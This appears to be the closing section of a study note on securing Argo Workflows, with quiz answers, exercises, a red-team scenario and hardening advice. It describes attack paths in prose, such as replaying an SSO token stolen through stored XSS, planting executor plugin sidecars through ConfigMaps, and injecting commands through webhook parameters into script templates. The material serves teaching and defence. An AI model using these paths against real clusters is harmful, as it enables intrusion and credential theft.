6. Why is a stored XSS in the Argo Workflows UI worse for SSO users than it would be with an `HttpOnly` session cookie?

> [!success]- Answers
> 1. "if the user has permission to create a workflow in a namespace, then it is OK to create pods or anything else for them in that namespace", and "There is no restriction on which service account in a namespace may be used."
> 2. The server's own service account. The mode is picked per request: a value that does not start with `Bearer v2:` is not an SSO token, `client` is not enabled, so the request falls through to `server` ([[10 - The Argo Server]]).
> 3. Edits to WorkflowTemplates by anyone with write access to them (restrictions are only as strong as template RBAC), and what an approved template itself does, including the service account it runs as.
> 4. From the agent pod, one per Workflow, in the Workflow's namespace. It is labelled `workflows.argoproj.io/component: agent`.
> 5. Add a ConfigMap labelled `workflows.argoproj.io/configmap-type=ExecutorPlugin`, which the controller loads as a plugin sidecar in that namespace's agent pods, and which wins a name clash with an installation-wide plugin. The discovery rule in `docs/executor_plugins.md` loads plugins from the Workflow's namespace as well as the installation namespace.
> 6. The `authorization` cookie is set without `HttpOnly` so the UI can read and write it. Script injected into the server's origin can read the session token and replay it, rather than only acting in the victim's browser while the page is open.

## Exercises

1. Read `argo-server-clusterole.yaml` and `workflow-controller-clusterrole.yaml` at v4.1.7. For each verb on Secrets, pods and `pods/exec`, write down which feature needs it and what you could remove if you do not use that feature.
2. Take a CI WorkflowTemplate you run. List every place a parameter appears and who controls its value. Rewrite every shell use to pass values through environment variables.
3. Design the egress NetworkPolicies for a `ci` namespace: one for step pods, one for agent pods. Decide which destinations each needs and how you block cloud metadata.
4. Read the three restriction-bypass advisories (GHSA-3wf5-g532-rcrr, GHSA-3775-99mw-8rp4, GHSA-48p8-g2fx-3wwm). For each, write the admission policy rule that would have contained it before the fix.
5. Map two of your teams to SSO RBAC service accounts. Write the `rbac-rule` expressions and precedences, then attack them: which group would a user need to join to get the other team's account?

## What changed in your mental model?

Before: Argo Workflows is a pipeline engine, and securing it means putting SSO in front of the UI. After: it is a pod factory with an API in front, and every route into it ends in a pod with a service account. The boundaries are the server's authentication mode, the namespace and its service accounts, admission policy, egress from step and agent pods, the controller's own namespace, and artifacts flowing in both directions. The advisory history shows where the code itself slipped: authorization on cache-backed endpoints, restriction allow-lists, archive extraction and credential logging.

## Can you explain this to a teammate?

A teammate wants to give the whole engineering organisation `create` on Workflows in a shared `ci` namespace "so people can run their own jobs", with the Argo Server in `sso` mode without RBAC. In two minutes, explain what each person would really be able to do, why, and what the safer setup looks like.

## Red-team this design

> The data platform runs Argo Workflows v4.0.3 with `--auth-mode=sso` and `--auth-mode=server` "so the CLI works without login". SSO RBAC is off. All teams submit into one `pipelines` namespace, whose `default` service account is bound to `edit` "because some jobs create ConfigMaps". Workflow restrictions are `Strict`, and every team can edit WorkflowTemplates in `pipelines` to maintain their own. HTTP templates call an internal model registry; there are no NetworkPolicies. A GitHub webhook triggers training runs through a WorkflowEventBinding that passes `payload.head_commit.message` as a parameter into a `script` template. Executor plugins are enabled for a chat notification plugin installed in `argo`.

What can go wrong?

> [!success]- Discussion
> - **`server` mode plus SSO without RBAC (T1):** anyone who reaches the server, logged in or not, is the server's service account: Workflows in any namespace, Secrets by name, `pods/exec`. Remove `server`; enable SSO RBAC.
> - **Shared namespace with `default` bound to `edit` (T4, T12):** every Workflow that omits `serviceAccountName` runs with `edit` in `pipelines`, and its token is in `main`. Every team can read every other team's Secrets there.
> - **`Strict` with editable templates (T6):** a team edits a template to whatever pod spec it wants and references it; on v4.0.3 a submitter could also override `podSpecPatch`, `hostNetwork`, `securityContext` and `serviceAccountName` (fixed in 4.0.2 for the first, 4.0.5 and 3.7.14 for the rest).
> - **Commit message into a script (T7):** a commit message is free text from anyone who can push; pasted into `source:` it runs commands in the training pod.
> - **No NetworkPolicy with HTTP templates (T9):** any Workflow author can make the agent pod call metadata endpoints and internal services.
> - **Plugins enabled (T10):** anyone who can create ConfigMaps in `pipelines`, which `edit` allows, can add plugin sidecars to agent pods there.
> - **Version (C2):** v4.0.3 predates the webhook body limit, the pod-gc crash fix and the executor credential-logging fix. Upgrade to v4.1.7.

## Common interview and system-design question

*"How would you run Argo Workflows for many teams on one cluster?"* A strong answer starts from "a Workflow is a pod with any service account in its namespace", so it gives each team its own namespaces with dedicated, minimal workflow service accounts and no shared powerful accounts, never lets tenants submit in the controller's namespace, and enforces the Restricted Pod Security Standard with matching executor and main-container security contexts. It puts the Argo Server in `client` plus `sso` mode with SSO RBAC, never `server`, and patches promptly because the server's own authorization code has had several advisories. It adds egress policy for step and agent pods, keeps the token out of `main`, treats parameters as untrusted text, uses key-only artifacts with prefix-scoped credentials, uses workflow restrictions only together with Git-managed templates, keeps executor plugins off or governed, sets parallelism limits and quotas, and ships server and audit logs for attribution.

## What to build next

Write an admission policy (with Kyverno, Gatekeeper or the built-in ValidatingAdmissionPolicy) that refuses Workflows in tenant namespaces that omit `serviceAccountName`, name a service account outside an allow-list, set `podSpecPatch`, or set `hostNetwork`. Then read [[08 - Threat Model - Argo Events Webhooks]], which models the event sources that often sit in front of these Workflows.

**Next:** [[08 - Threat Model - Argo Events Webhooks]]
